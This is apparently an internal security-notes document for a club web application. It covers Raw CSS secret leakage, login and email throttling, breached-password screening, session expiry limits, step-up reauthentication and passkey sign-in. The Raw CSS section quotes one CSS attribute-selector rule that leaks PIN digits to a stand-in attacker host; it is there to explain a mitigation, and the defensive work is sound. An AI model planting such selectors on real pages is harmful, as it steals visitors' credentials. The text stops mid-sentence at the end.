# Security Notes

This document captures security decisions and trade-offs that are too
implementation-specific for `SECURITY.md` at the repository root. The
root `SECURITY.md` covers the public reporting policy; this file
captures internal mitigations and operator-facing rationale.

## Secret entry on pages that carry Raw CSS

Audience: Developer, Agent.

### The rule

**A user-entered secret on a surface that injects administrator Raw CSS must
never be represented in a CSS-selectable DOM attribute, or in any other
selector-readable DOM metadata, while the secret is live.** The element's `value`
*property* may hold what the browser needs in order to submit; a stylesheet
selector must not be able to recover it.

Use `SecretInput` (`src/components/ui/secret-input.tsx`) for such a field. Do not
solve it by filtering CSS selectors, and do not move the secret to `data-*`,
`aria-*`, a hidden field or `title` — those are selectable too.

### Context

`buildClubThemeCss()` is the only build that appends the club's `rawCss` from
Admin → Website → Site Style, and its output reaches a page document in **three**
places, enumerated in
[`SECURITY-ATTACK-SURFACE.md`](SECURITY-ATTACK-SURFACE.md) → "Admin Raw CSS on
the public site": the website chrome (the `(website)` and `(website-dynamic)`
groups), the lodge display screen, and the pre-setup holding screen. Every other
shell injects `buildClubThemeAppCss()`, which excludes it by design. That bullet
is the count; do not restate it here or anywhere else.

A styling administrator is deliberately **outside** the trust boundary of a kiosk
PIN or a bearer token — the same boundary #2827 drew for the group-join payment
token.

React's controlled-input pattern breaks that boundary. On every update
`react-dom` writes `node.defaultValue`, and `defaultValue` reflects to the `value`
**content attribute** — so a controlled input publishes what the visitor has typed
to any selector on the page:

```css
input#hut-leader-pin[value^="14"] { background: url(https://attacker.example/14); }
```

Measured in real browsers before any fix was written, because jsdom is not
evidence about a browser. The per-engine matrix is in the attack-surface bullet
above; the full method and the raw observations are on issue #2981.

### Mitigation

`SecretInput` renders an **uncontrolled** input: neither `value` nor
`defaultValue` reaches the element, so `react-dom` never writes `defaultValue`
and no `value` attribute exists at any point. Both props are removed by the type,
so passing one is a compile error rather than a lint rule, and stripped at
runtime so an untyped spread cannot reinstate the leak. Input filtering runs
against the element's own property instead of being fed back as a prop.

### The kiosk PIN is masked, with a show toggle (#3460)

Owner decision, 14 Sep 2026. The hut-leader kiosk PIN field is
`type="password"` by default, so the digits are dots on screen: that removes
shoulder-surfing and leaves no glyph of the PIN's digits for an administrator's
`@font-face` ligature technique to measure (the mask dots reveal only the fixed
length). A **Show PIN** button (its label flips to **Hide PIN**, keyboard
operable, keeps focus in the field on a click, and `type="button"` so it never
submits) flips the same element to `type="text"`. Rendered glyphs therefore exist **only while the PIN is shown**,
which is the cost the owner accepted for letting a hut leader check a mistyped
digit. The #2981 rule holds in both states: the element still carries no `value`
attribute. The behaviour belongs to `SecretInput` (`revealable`), so any future
secret field gets it from the one primitive.

### What keeps it true

- `e2e/raw-css-secret-reflection.spec.ts` — the runtime pin. It saves real Raw
  CSS containing the oracle rules, types a known PIN into the real page, and
  fails if the attribute, a prefix selector or the computed style ever reveals a
  character, and asserts the field is `password` by default and `text` only
  while shown. This half cannot be replaced by a source scan.
- `src/lib/__tests__/raw-css-secret-input-census.test.ts` — the static half:
  which files inject the theme CSS (so a fourth sink cannot appear
  unclassified), which credential fields exist on those surfaces, and that
  `SecretInput` still passes no value into the DOM. Its own docblock names the
  four evasion shapes it cannot see.
- `src/components/ui/__tests__/secret-input.test.tsx` — filtering, caret
  repair and the show/hide toggle.

### Scope, and what is accepted

Bounded to credential-bearing fields — PIN/passcode, passwords, bearer/invite/
access tokens, API keys — on the Raw-CSS surfaces. Ordinary text fields (a name,
an email) are not in scope: they are not secrets the styling administrator sits
outside the boundary for, and the attendee-data residual the attack-surface
bullet records is the owner's ratified position on those.

A stylesheet can still observe these, and all of them are **accepted**. None is
character-wise, and for a fixed-length all-digit PIN none of them narrows the
search space at all:

- `:placeholder-shown` — whether the field is empty.
- `:valid` / `:invalid` — whether the value satisfies the field's `pattern`,
  i.e. whether six digits have been entered.
- the submit button's `disabled` attribute, which flips at the same moment and is
  therefore redundant with `:valid`.
- `:autofill` — whether a password manager filled it.
- `:focus` / `:focus-visible` — whether the visitor is in the field.
- `:user-invalid` — the same bit as `:invalid`, after interaction.

**Stated limit, not a residual: real password-manager autofill was not measured.**
The browser spec covers programmatic paste and keyboard entry. HTML autofill sets
the `value` property rather than the attribute, which is the same seam typing
uses, so it is reasoned rather than observed.

## Personal-data retention and Sentry Replay

Audience: Operator, Developer, Adopter.

The [personal-data retention schedule](PRIVACY_RETENTION.md) covers every
Prisma model that holds personal data, including indirect member links and
settings' officer attribution. The three new cleanup jobs ship OFF; review the
candidates and configured periods before enabling them in Admin → Club settings → Privacy & Retention (`/admin/settings/privacy-retention`).

Sentry Replay is an explicit club opt-in and defaults OFF. Before enabling it,
the club's privacy notice must **name Sentry Replay** and explain the recording
and its purpose, including what information can leave the application for
Sentry and the applicable retention. Review the Sentry project's retention and
access settings as part of that disclosure. Ordinary error reporting and
session replay are separate decisions; enabling error reporting does not
constitute the club's Replay opt-in. A recording stores addresses, which masking
does not cover: the page's own, the ones visited, and every link in the page. So
`src/lib/sentry-replay-redaction.ts` redacts each one before the recording stores
it, and the replay's summary before it is sent. Replay also does not run at an
address the log redactor knows carries a token, such as an emailed link waiting
for its button.

Sentry's session tracking is a third thing, and it is off on the server and in
the browser (#5262): the server sends Sentry no count of requests and no session
record for the server process, and the browser sends no session record for a
page load. Error events and performance traces, tagged with the installed
version, are unaffected. [CONFIGURATION.md](../CONFIGURATION.md#sentry) says
what was sent before.

Open tabs recheck the Replay setting every minute and when they regain focus
or become visible. Saving retention settings refreshes the current tab
immediately on the process handling that save. Other processes may retain the
previous policy for up to 60 seconds; combined with minute polling, an open tab
can take up to two minutes to observe a change while visible. The public policy
endpoint is rate limited and caches only the non-personal opt-in in process.
A failed policy read stops recording once the cached policy expires; background browser timer
throttling can delay the periodic refresh until the tab becomes visible.

## Per-account password throttle (#4609)

Audience: Operator, Developer.

The per-address limiter (`rateLimiters.login`: 30 attempts per 15 minutes per
internet address) counts Auth.js POSTs except the exact `signout` and `session`
actions. Credentials and magic-link callbacks, Google sign-in starts and unknown
future POST actions count; GETs do not. This larger shared-network budget is a
backstop against account spraying alongside the per-account password throttle.
Sign-out and session updates neither consume this budget nor get refused by it
(`INV-AUTH-011`).

A refusal is HTTP 429 with `Retry-After`, `X-RateLimit-*`, and a JSON `url` for
next-auth pointing at `/login?error=ADDRESS_THROTTLED&code=ADDRESS_THROTTLED`.
Password, Google redirects and magic-link pages show the same network wait,
without identifying an account. Since next-auth's `signIn` result does not expose
`Retry-After`, the message says to wait a few minutes. A refused magic link is
not consumed: **Try again** retries its token from memory, while the visible URL
stays scrubbed. Reopening the original email link also works while it is valid.
Other routes' 429 bodies are unchanged. The counter id remains `login`; during a
blue/green cutover the old slot retains its stricter budget. Store failures keep
the existing reduced per-process fallback.

The per-address limiter cannot see one account guessed from many addresses — a botnet, a phone
network, a cloud provider. A second count, kept per account, closes that gap.
The rules are `INV-AUTH-001` to `INV-AUTH-004` in
[`invariants/authentication.md`](invariants/authentication.md); this section
holds the threat, the behaviour and the limits.

**What a member sees.** Five unsuccessful password attempts on one account,
from any addresses, start a wait: 30 seconds, doubling after each further
attempt to 15 minutes. An hour with no attempt forgets the count. During the
wait the sign-in page says "Too many sign-in attempts for this account. Please
wait a few minutes and try again", adding "or use another way to sign in below"
when the club has emailed sign-in links or Google switched on. A correct
password after the wait signs in as before and clears the count; so does a
completed password reset.

**Changing a password (#4640).** The authenticated change-password route shares
this budget, keyed on the member's stored email. Wrong current passwords count
alongside sign-in guesses. While waiting, it returns HTTP 429 with
`LOGIN_THROTTLED` and a generic wait message, without comparing the password or
changing it. A valid current password after the wait clears the shared count,
including when the member must change their password. Session and input checks
run first; this route accepts no account identifier to guess against.

**Enumeration parity at sign-in.** The throttle answers before any member record is read,
and its answer — `LOGIN_THROTTLED`, one message — is the same for a real, an
unknown, an inactive and a deleted account, after the same dummy bcrypt
compare. Unknown emails are counted exactly as real ones, so a throttled real
account and a throttled unknown email look the same. One thing does differ: a
valid sign-in or completed reset on a real account clears its count, which an
unknown email's count never is (see the stated limits).

**Password comparison cost (#4639, #4934).** All account passwords and
hut-leader PINs go through `src/lib/password-hashing.ts`. Its asynchronous
`@node-rs/bcrypt` calls run on libuv's worker pool, leaving the request event
loop free. Account hashes use `PASSWORD_BCRYPT_COST` (13); PINs retain their
separate policy. Refused sign-ins use the same verifier with the precomputed
`DUMMY_PASSWORD_HASH`. Placeholders and imports store the distinct
`UNUSABLE_PLACEHOLDER_PASSWORD_HASH`, a valid cost-13 bcrypt hash of a discarded
random value, without hashing per account. It must be a hash, not a marker:
if login is later enabled, a wrong password still spends a full compare until
the screened setup/reset flow replaces it with a real password.

Regression tests compare both constants' encoded cost with a newly generated
hash; changing the cost requires regenerating both.

**Older stored hashes (#5261).** Passwords set before a cost rise stay at their
original cost until the member proves them. After a successful password
sign-in, or a password step-up, `src/lib/password-rehash.ts` hashes the same
password at `PASSWORD_BCRYPT_COST` and saves it. It runs once the password is
proved and before any second factor is asked for, so a sign-in that stops at
the second step has still upgraded the hash. The save changes only
`passwordHash`, so no session ends and the member notices nothing, and it
matches only while the stored hash is still the one just proved: a password
changed or reset at the same moment is never overwritten. A failed save is
logged and retried at the next sign-in; a refused sign-in never writes. The
new hash is standard bcrypt, so an older release running beside this one
during an upgrade still reads it. Raising the constant again upgrades the same
way.

A wrong password against an older hash would otherwise be answered faster
than an unknown email. Before refusing, sign-in therefore hashes the attempt
at each cost from the stored one up to one below `PASSWORD_BCRYPT_COST`,
discarding the results, which brings the total work to one compare at the
current cost.

What remains: an account that never signs in with a password again, such as a
passkey, Google or email-link user, keeps its older cost. Its sign-in timing
already matches an unknown email; the only difference is that its hash is
cheaper to attack if the database itself is stolen. No password can be
re-hashed without the password, so there is no background migration.

The pinned native dependency ships Linux glibc and Alpine musl binaries for
amd64 and arm64 without an install script. Next.js externalises it by default.
The default four libuv workers also serve filesystem, DNS lookup and compression
work. This change does not require setting `UV_THREADPOOL_SIZE`: profile the
actual workload before tuning it, and record any change as a new load-test
resource profile. A census rejects bcrypt imports outside this module, including
operator scripts and seeds; `bcryptjs` remains a development-only compatibility
oracle in tests (`INV-AUTH-013`).

**What is stored.** `LoginThrottle` holds an HMAC-SHA256 of the lower-cased
email under `AUTH_SECRET` (domain label `login-throttle:v1:`), a count and the
time of the last counted attempt. No address is stored or logged. Rows are
deleted on a valid password or a completed reset; a row idle for an hour is
deleted by the daily `data-pruning` job, or sooner by a ten-minute sweep in a
process that is handling password sign-ins
([retention schedule](PRIVACY_RETENTION.md)).
**Rotating `AUTH_SECRET` changes every key, which resets every count.**

**Under load on one account.** A claim waits at most one second for the
account's row; a claim that cannot have it answers with the same wait message,
uncounted. An account already waiting is refused from a plain read, without
queuing for the row, so a burst of guesses on one account cannot hold the
connection pool.

**If the store fails.** The claim falls back to a bounded per-process count at
the #1142 divided budget (one free attempt, then the same doubling wait), logs
at most once a minute naming no address or key, and never refuses a sign-in
because of the failure itself.

**Stated limits.**

- **An attacker can keep re-triggering the wait.** Refused attempts cost the
  attacker nothing on the account's count, and the per-address limiter does not
  stop many addresses. Someone who knows an officer's email can send a guess
  each time the 15-minute wait ends and keep password sign-in waiting, and a
  password reset buys back only five attempts. The officer still has any other
  way in the club has switched on — emailed sign-in links (off by default) or
  Google. The owner accepted this on #4609; an exemption for known devices
  would need a new plan on #4454.
- **During a blue/green cutover the old slot has no per-account throttle.** The
  migration is expand-only and the draining release never names the table, so
  guesses routed to the old slot are counted only by the per-address limiter.
  Protection is complete once the old slot drains.
- **A recent valid sign-in shows as a reset count.** A valid password or a
  completed reset clears the count (the issue's rule, and the owner's decision
  for resets), and an unknown email's count is never cleared. So someone who
  sends four wrong guesses and, within the hour, two more can tell from whether
  the last one waits that a real account's owner signed in or reset in between
  — proving the account exists and roughly when it was used. A throttled real
  account and a throttled unknown email still look the same.
- **In-memory fallback counts per process.** While the store is down — or the
  connection pool is too busy to give a claim a connection within a second —
  each replica counts on its own, at the divided budget, without reading the
  stored count; a restart forgets them.
- Password sign-in and authenticated current-password checks only: emailed sign-in links, Google, two-factor code entry
  (its own lockout) and lodge PIN sign-in are separate, and forgot-password and
  sign-in-link requests have their own per-account limits
  ([below](#per-account-email-request-limits-4613)).

## Per-account email request limits (#4613)

Audience: Operator, Developer.

"Forgot password" and "email me a sign-in link" are each limited to 5 requests
an hour from one internet address. That cannot see one account requested from
many addresses, which could fill a member's inbox with emails they did not ask
for, paid for from the club's sending quota and reputation. A second count, per
account, closes that gap. The rule is `INV-AUTH-005` in
[`invariants/authentication.md`](invariants/authentication.md#inv-auth-005).

**What a member sees.** Each route sends at most **3 emails an hour to one
account**, however many addresses ask; the two routes count separately. The
fourth request in the hour gets the usual "check your email" answer and no
email. The window is fixed, not sliding: the count resets an hour after that
account's first counted request.

**Enumeration parity.** The limit is decided from the account key alone, before
any member record is read (and, for sign-in links, before the module setting is
read). A limited request answers HTTP 200 `{ success: true }`, byte for byte the
answer to an accepted request, a real account and an unknown email alike.
Unknown emails are counted exactly as real ones.

**What is stored.** The count lives in the shared `RateLimitCounter` table
under `forgot-password-account:account:` or `magic-link-request-account:account:`
followed by the account key the password throttle uses: an HMAC-SHA256 of the
lower-cased email under `AUTH_SECRET` (`INV-AUTH-001`). No address is stored or
logged, and rows go with the ordinary rate-limit cleanup
([retention schedule](PRIVACY_RETENTION.md)). Without an auth secret the count
stays in the process.

**If the store fails.** The count falls back to the #1142 per-process budget,
3 divided by 4 and rounded down to a floor of 1: one email per account per hour
on each replica. The routes still answer; a store failure never blocks a request.

**Stated limits.**

- **Anyone can use up a member's hourly allowance.** A sender who knows a
  member's email can request three emails each hour, after which the member's
  own request that hour sends nothing. The member still has the emails already
  sent, and the next hour's allowance. This trades a delay for the member
  against an unbounded stream to their inbox.
- **A limited request skips the database read**, so it can answer slightly
  faster than an accepted one. That timing shows only that the limit was
  reached, never whether the account exists.
- **In-memory fallback counts per process.** While the store is down, each
  replica counts on its own and a restart forgets the count.
- **During a blue/green cutover the old slot has no per-account limit.** The
  draining release never calls it, so requests routed to the old slot are
  counted only by the per-address limiter. Protection is complete once the old
  slot drains.

## Breached-password check (#4610)

Audience: Operator, Developer.

A password reused from a breached site passes any length or character rule,
and it is the first thing an attacker tries. So when a person chooses a
password, the app asks a public breached-password service whether it has been
seen in a breach, and refuses it if so. The rules are `INV-AUTH-006` in
[`invariants/authentication.md`](invariants/authentication.md#inv-auth-006); this section
holds the behaviour and the limits.

**Where it runs.** Changing a password, choosing one from a reset or
account-setup link, an officer setting a kiosk password (Lodge settings), and
the install-time seed's `SEED_ADMIN_PASSWORD` and `SEED_LODGE_PASSWORD`, each
checked only when its account is missing, and both before the seed writes
anything. The seed runs before the club setting exists, so it always checks,
and a breached password stops it, with nothing written, and a message naming
the variable.
Self-registration is retired (`/api/auth/register` answers 410), and the
other ways an account is created (admin creation, imports, approved
applications, placeholder contacts) store a random placeholder, so the
person's first real password is chosen through the reset or setup link and
screened there. A refused password answers HTTP 400
with code `PASSWORD_BREACHED` and a plain message asking for another; a reset
or setup link stays usable, so the person can try again. Sign-in never runs
the check, and passwords already set are not re-checked.

**What leaves the server.** The app makes the password's SHA-1 hash and sends
only its first five hex characters to
`https://api.pwnedpasswords.com/range/<prefix>` (the k-anonymity "range"
method), with the `Add-Padding` header so every answer is a similar size. The
service returns every listed hash suffix sharing that prefix, and the match is
made on the server. No password, full hash, email or member id is sent, and no
log line carries the prefix. Sentry instruments outgoing fetches, so the server
init configures its Node fetch integration to ignore the range request
(`ignoreOutgoingRequests`): it gets no span, no breadcrumb, and no
`sentry-trace` or `baggage` header sent to the service. As a backstop, the
shared privacy options every `Sentry.init` spreads
(`src/lib/sentry-privacy-options.ts`, keyed on the endpoint constant) drop any
span naming the range URL, scrub the prefix from any span that still reaches
`beforeSendSpan`, drop the fetch breadcrumb, and scrub it from every error
event. Deployments that restrict outbound traffic must allow HTTPS to
`api.pwnedpasswords.com`
([`CONFIGURATION.md`](../CONFIGURATION.md#outbound-network-access)).

**Club setting.** On by default. A Support & System editor can switch it off
under **Admin → Club settings → Login & Security → Password policy** ("Refuse passwords found
in public data breaches"); it is saved and audited with the rest of the card
and travels in a configuration export. Switched off, no request is made.

**If the service is slow or down.** It fails open: with no answer within three
seconds, a network error, a non-200 or a malformed answer, the password is
accepted and a warning naming only the failure class is logged. An outage
elsewhere never stops a member setting a password or finishing setup.

**Every place a password is written is counted.**
`src/lib/__tests__/password-hash-writer-census.test.ts` parses every
`passwordHash` writer under `src/`, `prisma/` and `scripts/`: property writes,
and raw-SQL `INSERT` or `UPDATE` literals naming the column. A writer must
either be guarded — a `const` bound to the awaited `screenChosenPassword`
result (a conditional, `||` or `??` chain must screen on every branch, or leave
the unscreened one to a write inside a matching `if` or ternary arm, as in
`password ? await screen(password) : { ok: true }` guarded by `if (password)`;
the matching test names only stable values: an unreassigned `const`, a
parameter or a literal), then an `if (!result.ok)` that returns, both in a block
enclosing the write and before it, where the screened argument and the written hash's
`hashPassword` input resolve to the same unreassigned `const` or parameter, and
the call does not switch the check off — or be listed as exempt with its reason (placeholders, imports,
erasure, the local demo seed and SQL fixtures store generated or unusable
hashes). For an exempt writer the census also traces the value it writes,
through `const` bindings and the `hashPassword` input, and requires random
bytes, the imported unusable-placeholder constant, the erased-account sentinel or a fixed literal (for raw SQL, the value
written inline: no template holes, bind placeholders or bind arguments), so an
exemption cannot come to cover a typed password. A writer that stores a
parameter, or copies the `passwordHash` of an object built in the same
function, names the writer that produced the value (`valueFrom`), which must
be screened or traced to a generated value; a copy counts only when its object
was built by a generated or screened writer and nothing changes that object
afterwards (a write, an alias that writes, or any call that receives it or one
of its elements; a read-only array method that calls back with the elements is
exempt only when given an inline function that does not read `arguments`,
whose element and array parameters are followed as aliases; a named one is a
hand-over). A screen likewise stops counting
when, after it, an alias or a call changes the screened object, and for a write
inside a loop, anywhere in that loop, or inside a function, anywhere after the
function is made; a function declaration can run before the screen, so a screen
outside it never counts. Only the local
demo seed is listed as untraced. A new
writer in neither list fails the build. It cannot see SQL assembled by
concatenating separate literals or read from a `.sql` file at run time, or a
change made while an earlier call is suspended (`const p = save(...);
Object.assign(b, ...); await p`): there is no async-flow analysis (#4764).

**Stated limits.**

- **Fail-open means an outage lets a breached password through.** That was
  chosen over blocking members (#4610); the warning in the log is how an
  operator sees it happening.
- **The prefix narrows the password to one of several hundred listed hashes.**
  That is the method's design: the service learns a bucket, not the password,
  and nothing ties the request to a member beyond the server's own address.
- **During a blue/green cutover the old slot does not check.** The migration
  only adds the setting column, and the draining release never reads it.
- **The install-time seed fails open too.** If the seed host cannot reach
  the service, `SEED_ADMIN_PASSWORD` and `SEED_LODGE_PASSWORD` are accepted
  unchecked, as any chosen password would be. The seed admin must still change
  password on first sign-in, which is screened; nothing forces the seed
  kiosk's password to change.
- **The local demo seed is not screened.** `pnpm run db:seed:demo` hashes
  `DEMO_SEED_PASSWORD` (or its published default) for local demo accounts; it
  refuses to run without `ALLOW_DEMO_SEED=1` and never seeds a production
  account.

## Session idle expiry and the lodge kiosk (#4612)

Audience: Operator, Developer.

A signed-in session ends after **8 hours without use**. The lodge kiosk account,
signed in on the shared lodge tablet, is the one exception: **30 days without
use**, so the tablet is not signed out after a quiet night (owner decision,
2 Nov 2026). "Use" is any refresh of the session; the kiosk page refreshes it
when it loads and when it regains focus, and each refresh starts a full window
again.

**Which account is the kiosk.** The app's own record class,
`isLodgeKioskAccount` in `src/lib/member-roles.ts`: `LODGE` is the record's
whole classification, the User Type the member page shows as "Lodge (kiosk
account)". Holding `LODGE` is not enough. It is a checkbox any officer can
also have, so a Full Admin, a Booking Officer or a custom-role holder who also
holds `LODGE` is an ordinary account and keeps 8 hours. A record holding only
`USER` and `LODGE` classifies as the kiosk (`member-roles.test.ts` pins this)
and so gets 30 days: to keep a person who uses the lodge tools on 8 hours,
give them a second role or untick Lodge. The `jwt` callback
stamps a `kioskAccount` claim from the member row on every refresh. That claim
only nominates a session for 30 days: before granting them, the refresh reads
the member row again and confirms it is still the kiosk and still holds this
session.

**Where it is decided.** `src/lib/session-idle-expiry.ts` holds both windows
and the rule. Auth.js stamps the token's `exp` and the cookie's `Expires` from
one number, `session.maxAge`, each time it writes the cookie, and offers no
per-token hook. So `buildRequestAuthConfig` in `src/lib/auth.ts` sets
`session.maxAge` per request from the session cookie the request carries; the
token and the cookie therefore always agree. The earlier per-token `exp` line
in the `jwt` callback was overwritten by that re-encode and did nothing; it is
gone. `auth-session-idle-expiry.test.ts` proves both windows end to end through
the real Auth.js handler on the frozen clock.

**Accepted limits.** Every decision on doubt fails towards the shorter window.

- A sign-in starts with 8 hours; the kiosk page's first refresh, straight after
  it loads, re-issues 30 days.
- Only the session endpoint (`/api/auth/session`) reads the incoming token.
  Signing in as another member on the kiosk tablet, while the kiosk cookie is
  still there, gives that member the ordinary 8 hours.
- The window is chosen before the `jwt` callback re-reads the member row, so
  a session whose incoming `kioskAccount` claim is `true` has its row read
  first, with the callback's own loader (`loadSessionMemberSecurity`), kiosk
  test (`isKioskSessionMember`) and revocation rules (`isRevokedMemberSession`
  in `src/lib/session-member-security.ts`). It gets 30 days only if the row is
  still the kiosk and the session is not revoked; a missing row, any other row
  or a failed read gives 8 hours. So when the kiosk stops being the kiosk (its
  `LODGE` role removed, or a second role added) or its login is switched off,
  the very next refresh re-issues 8 hours. This costs one query, on kiosk
  refreshes only.
- Turning an account into the kiosk takes one refresh longer: its incoming
  claim is still `false`, so that refresh re-issues 8 hours and stamps the
  claim for the next.
- A cookie already issued keeps its expiry until a refresh re-issues it; the
  kiosk page refreshes on load and on focus. A role change that lands between
  the window's row read and the callback's, inside one request, is seen on the
  next refresh. Neither widens what the session may do: what the account may
  do is read afresh from the database on every request, as for any account,
  and switching its login off ends the session outright.
- A token issued before the `kioskAccount` claim existed carries none, so it
  gets 8 hours; its first refresh stamps the claim.
- The hut-leader PIN session on the same tablet is separate: 10 minutes idle,
  12 hours in total (`lodge-pin-session-timing.ts`).
- This is the idle window only. The ceiling on a session's total age, measured
  from sign-in, is the next section.

## Maximum session age (#4611)

Audience: Operator, Developer.

The idle window above ends a session nobody uses, but every refresh slides it
forward, so a browser in daily use, or a stolen session cookie replayed every
few hours, would otherwise stay signed in for ever. So every session also ends
a fixed time **after sign-in**, however active it is. The rules are
`INV-AUTH-007` in
[`invariants/authentication.md`](invariants/authentication.md#inv-auth-007);
this section holds the behaviour and the limits.

**The limit.** A club setting, **7 days** by default, any whole number of hours
from 8 to 720 (30 days). A Support & System editor sets it under **Admin → Club settings →
Login & Security → Password policy** ("Sign members out after (hours)"); it is
saved and audited with the rest of the card, travels in a configuration export,
and a value outside the range is refused on save. The lodge kiosk account (the
classification in the section above) keeps its own **30 days**, which the club
setting never shortens or lengthens.

**How it is measured.** Signing in stamps the token's `sessionIssuedAt` once.
Every later refresh re-runs the `jwt` callback in `src/lib/auth.ts` without
re-stamping it, so neither activity, a role change, a two-factor verification
nor a refresh moves it. The JWT's own `iat` is renewed on every refresh and is
never used. On each refresh the callback asks `isSessionPastMaxAge`
(`src/lib/session-max-age.ts`) whether the incoming stamp is at least the limit
old; if so it sets `sessionInvalidated`, the same flag a revoked session
carries, and `auth()` answers no session. The setting is read on every
refresh, so a change applies to people already signed in on their next
request.

**Once per request, not once per call (#4938).** `auth()` and the module
flags it reads are memoised with React `cache()`, so a page's layout, guard
and page share one refresh: the member, module-settings and login-security rows
are read once per page render. The memo ends with the render, so every change
above still reaches the next request. Route handlers and server actions are not
renders: each `auth()` there refreshes, as before.

**What the person sees.** The same as any ended session: the next page load
goes to sign-in with the page as the return path, and an API call answers 401.
Signing in again starts a new clock.

**A token without a readable stamp is expired.** Every token minted since
`sessionIssuedAt` was introduced carries one, so in practice this ends only
tokens from before it, or ones not minted by the app.

**Stated limits.**

- **Upgrading ends every session already older than the limit**, on its next
  request: with the default, anyone who signed in more than 7 days before the
  release signs in again, and the lodge kiosk tablet does if it was signed in
  more than 30 days before. Plan the release accordingly.
- **The kiosk tablet must be signed in again every 30 days**, even in daily use.
- **The decision is recomputed on every read, not stored on the server.** The
  session is a signed token with no server-side session store. The
  `sessionInvalidated` flag is saved into the cookie only when the browser
  refreshes its session through `/api/auth/session`; a bare `auth()` (a page
  render, a route handler) never writes the cookie, so a past-limit cookie
  replayed without reaching that endpoint is judged afresh from its sign-in
  stamp each time. It is refused while the limit stands, but raising the
  setting, or the account becoming the kiosk, re-admits a session past the
  old limit that was never saved as invalidated. No server-side state is
  kept to prevent that.
- **The cookie is not destroyed at the limit.** While a tab keeps fetching
  `/api/auth/session` it is re-issued, still refused; otherwise it lapses
  after the idle window.
- **A failed settings read fails the refresh closed.** The session endpoint
  clears the cookie, as for a failed member read, and a bare `auth()` reads no
  session; it never extends a session.
- **During a blue/green cutover the old slot does not apply the cap.** The
  migration only adds the setting column, and the draining release never reads
  it; the first request the new slot serves applies it.

**Rotating the kiosk password ends its sessions (#4742).** `PUT
/api/admin/lodge` stamps `passwordChangedAt` with the new password hash, as the
member change- and reset-password routes do, so `isRevokedMemberSession` ends
every kiosk session issued before the rotation at its next refresh, whatever
window it holds. `admin-lodge-route.test.ts` feeds the written row to that rule.

## Confirm it's you (#4616)

Audience: Operator, Developer.

**The threat.** A session left open on a shared lodge computer looks the same
five minutes or five days after sign-in. Nothing could ask "is this still you?"
before a destructive action.

**What an officer sees.** The listed routes call the check, which is on
(#4620; `OFFICER_SIGN_IN_ENFORCED` is the one-line rollback). The five minutes
is not a setting. A confirmation older than five minutes gets a small dialog. They enter the code from their authenticator
app, their passkey, or their password if they have neither an app nor a
passkey. An emailed code is never accepted, and nor is a recovery code. The
dialog then sends the original request once more, with the same body.

**What is stored.** The session token carries `lastAuthenticatedAt`. A password
sign-in writes it only when no authenticator factor is still owed (an email
factor does not count as owed). An authenticator-app code or a passkey at
sign-in writes it; the code that enrols a new app or emailed code does not. An emailed link,
Google, a recovery code, and an emailed code do not, and none of them clears a
stamp already there.
Consuming a single-use `SessionReauthChallenge` still writes it. That
reauthentication challenge is a keyed hash bound to that member, with a
two-minute life. Separately, the two-factor session challenge is stored as a
keyed hash of a token whose prefix is the kind (`TOTP`, `TOTP_ENROLMENT`,
`PASSKEY`, `EMAIL`, `EMAIL_ENROLMENT` or `RECOVERY`), so the browser cannot set the time or the
kind. The five minutes
is a security floor, not a club setting (`INV-AUTH-008`).

**Failed attempts.** A wrong authenticator code counts toward the existing
two-factor lockout (five failures, then fifteen minutes). Failed attempts
recorded at the same moment are each counted, because the count is kept by
the database rather than read and written back (#5610). A wrong password
counts toward the per-account password throttle, the same budget as sign-in.
A proof the person is not allowed to use still counts, so the dialog is not a
free guessing oracle.

**Stated limits.**

- **Only the routes listed in `step-up-routes.ts` ask (#4619).** Everything
  else an officer does needs no fresh proof.
- **Changing a factor asks for a fresh proof first (#4620 review).** Adding an
  authenticator app, a passkey or an emailed-code factor, removing a passkey,
  or regenerating recovery codes needs a proof from the last five minutes,
  made with a factor the member already holds. For an app or a passkey that
  is "Confirm it's you" with it, however the member signed in: a member who
  holds a passkey but still signs in with an emailed code confirms with the
  passkey before removing it or adding another. For an emailed code that the
  club-wide two-factor module asks for at sign-in, held with no app and no
  passkey, it is a sign-in completed with that code; the dialog cannot take
  an emailed code, so the member is told to sign in again. Enrolling an
  emailed code, like enrolling an app, is not that sign-in, so a member who
  has just enrolled one signs in again before adding a passkey. A password confirmation never stands in for a factor. A member
  with no factor may instead use a sign-in from the last five minutes, so an
  officer whose factors were reset can enrol straight after signing in, by
  password, Google or emailed link; once that sign-in is older, they are told
  to sign in again. An emailed code that sign-in never asks for (module off)
  guards nothing, so its holder enrols as a member with no factor.
  `factor-change-proof-census.test.ts` lists every route that changes a factor
  and fails when one does not ask, or does not return the refusal.
- **A recovery code signs a member in but does not let them change their
  factors.** It writes no stamp and no factor time, the session records that
  its sign-in used one, and the dialog accepts only the app or a passkey from
  someone who holds one. So an officer who lost their
  authenticator app and signed in with a recovery code cannot add a passkey
  or regenerate their codes themselves. The way back is the factor reset
  under [Officer two-factor](#officer-two-factor-4618): another Full Admin's
  reset button, or `pnpm run auth:reset-factors` on the server. They then
  enrol afresh at their next sign-in. Whenever the dialog asks for an app or
  a passkey it says so: "Lost your authenticator app or passkey? Ask a club
  administrator to reset your factors".
- **A passkey confirms the same way it signs in (`INV-AUTH-009`).** The dialog
  offers it only for a passkey this member has saved. The public key is not
  in the session or the audit row.
- **During a blue/green cutover the old slot has no stamp and no check.** The
  migration only adds the challenge table. Draining code never reads it.

## Passkey sign-in (#4614)

Audience: Operator, Developer.

**Why.** A passkey saved on the profile can sign the member in by itself.
The sign-in page always shows **Sign in with a passkey**. It does not ask
for an email, and it does not send the member to a second page. For an
officer who must use an app or a passkey, this sign-in is that challenge.

**What.** The options request looks up no member and stores a two-minute
challenge with no member on it. A cross-site request for options or the
check is refused before it can spend that route's address limit. The check
consumes that challenge before it loads the credential, and it requires the
device to verify the person. The answer is a ticket that lasts one minute, names the passkey
that signed, and is stored only as a hash. The session is created from
that ticket. Failures before a valid passkey all look the same, including
a cancelled prompt, an unknown key, a two-factor lockout and a kiosk
account. An unverified email and a forced password change are named only
after the passkey has already worked. Options and the check each allow 30
attempts per 15 minutes per address. That limit is not the password
throttle. Keys already saved keep working as a second step; they are not
registered again. This sign-in starts the five-minute "Confirm it's you"
clock. Deleting a passkey deletes the tickets it issued, ends the
sessions that signed in with it, and ends an AI app connection that
sign-in approved. A factor reset does the same for every
passkey on the account. A backwards counter is recorded only after the
signature has been accepted.

**Stated limits.** The ticket travels in the JSON response; only its hash
is stored. The challenge itself is the plaintext the browser already holds,
as for every other passkey ceremony.

## Single-use authenticator codes (#5610)

Audience: Operator, Developer.

**Why.** An authenticator-app code is accepted for its 30-second step and one
